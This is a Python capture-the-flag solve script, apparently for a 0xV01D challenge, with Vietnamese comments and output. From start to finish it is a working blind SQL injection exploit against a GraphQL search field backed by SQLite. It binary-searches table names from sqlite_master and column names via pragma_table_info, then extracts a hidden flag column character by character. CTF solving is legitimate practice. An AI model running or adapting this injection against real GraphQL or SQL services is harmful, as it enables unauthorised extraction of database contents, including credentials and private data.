import requests
import string
import sys

url = "http://678-f344609b.challs.0xv01d-ctf.xyz/graphql"

def check(payload):
    q = {"query": f'query {{ users(search: "{payload}") {{ username }} }}'}
    try:
        r = requests.post(url, json=q).json()
        return len(r.get("data", {}).get("users", [])) > 0
    except:
        return False

def get_length(query):
    low = 1
    high = 200  # Rút ngắn giới hạn vì chúng ta đã tối ưu độ dài
    while low <= high:
        mid = (low + high) // 2
        if check(f"a%' AND length({query}) >= {mid} AND '%'='"):
            low = mid + 1
        else:
            high = mid - 1
    return high

def get_string(query, length):
    res = ""
    for pos in range(1, length + 1):
        low = 32
        high = 126
        while low <= high:
            mid = (low + high) // 2
            hex_mid = f"{mid:02X}" 
            if check(f"a%' AND hex(substr({query}, {pos}, 1)) > '{hex_mid}' AND '%'='"):
                low = mid + 1
            else:
                high = mid - 1
        res += chr(low)
        sys.stdout.write(f"\r    -> {res}")
        sys.stdout.flush()
    print()
    return res

print("[*] 1. Trích xuất danh sách Bảng (Siêu tốc)...")
tables_query = "(SELECT group_concat(name) FROM sqlite_master WHERE type='table' AND name != 'sqlite_sequence')"
tables_len = get_length(tables_query)
tables_str = get_string(tables_query, tables_len)

tables = tables_str.split(',')
print(f"\n[+] Các bảng hiện có: {tables}\n")

flag_col = None
flag_table = None

print("[*] 2. Quét tên cột của từng bảng để tìm cờ...")
for table in tables:
    print(f"[*] Đang quét bảng `{table}`:")
    # Dùng pragma_table_info để lấy trực tiếp tên các cột, nối nhau bằng dấu phẩy
    cols_query = f"(SELECT group_concat(name) FROM pragma_table_info('{table}'))"
    cols_len = get_length(cols_query)
    
    if cols_len > 0:
        cols_str = get_string(cols_query, cols_len)
    else:
        # Nếu SQLite quá cũ, dùng replace để xóa sạch khoảng trắng
        print("    (Fallback sang chế độ xóa khoảng trắng)")
        cols_query = f"(SELECT replace(sql, ' ', '') FROM sqlite_master WHERE name='{table}')"
        cols_len = get_length(cols_query)
        cols_str = get_string(cols_query, cols_len)
        
    # Phân tích xem có cột nào khả nghi không (khác với 5 trường public)
    known_cols = ['id', 'username', 'displayName', 'role', 'bio', 'displayname']
    for col in cols_str.split(','):
        # Trích xuất tên cột nếu đang dùng Fallback
        clean_col = col.split('(')[0].strip() if 'CREATETABLE' in cols_str else col.strip()
        
        if clean_col.lower() not in known_cols and clean_col != "":
            print(f"    [!] Phát hiện cột ẩn cực kỳ khả nghi: `{clean_col}`")
            # Xác nhận xem cột này có chứa chuỗi 0xV01D không
            if check(f"a%' AND EXISTS(SELECT 1 FROM {table} WHERE {clean_col} LIKE '%0xV01D{{%') AND '%'='"):
                flag_table = table
                flag_col = clean_col
                break
    
    if flag_col:
        break

if flag_col and flag_table:
    print(f"\n[*] 3. BINGO! Bắt đầu lôi cờ từ bảng `{flag_table}`, cột `{flag_col}`...")
    flag_query = f"(SELECT {flag_col} FROM {flag_table} WHERE {flag_col} LIKE '%0xV01D{{%' LIMIT 1)"
    flag_len = get_length(flag_query)
    flag = get_string(flag_query, flag_len)
    print(f"\n[🎉] CHÚC MỪNG! FLAG CỦA BẠN LÀ: {flag}")
else:
    print("\n[-] Không tìm thấy cột nào chứa cờ. Vui lòng kiểm tra lại!")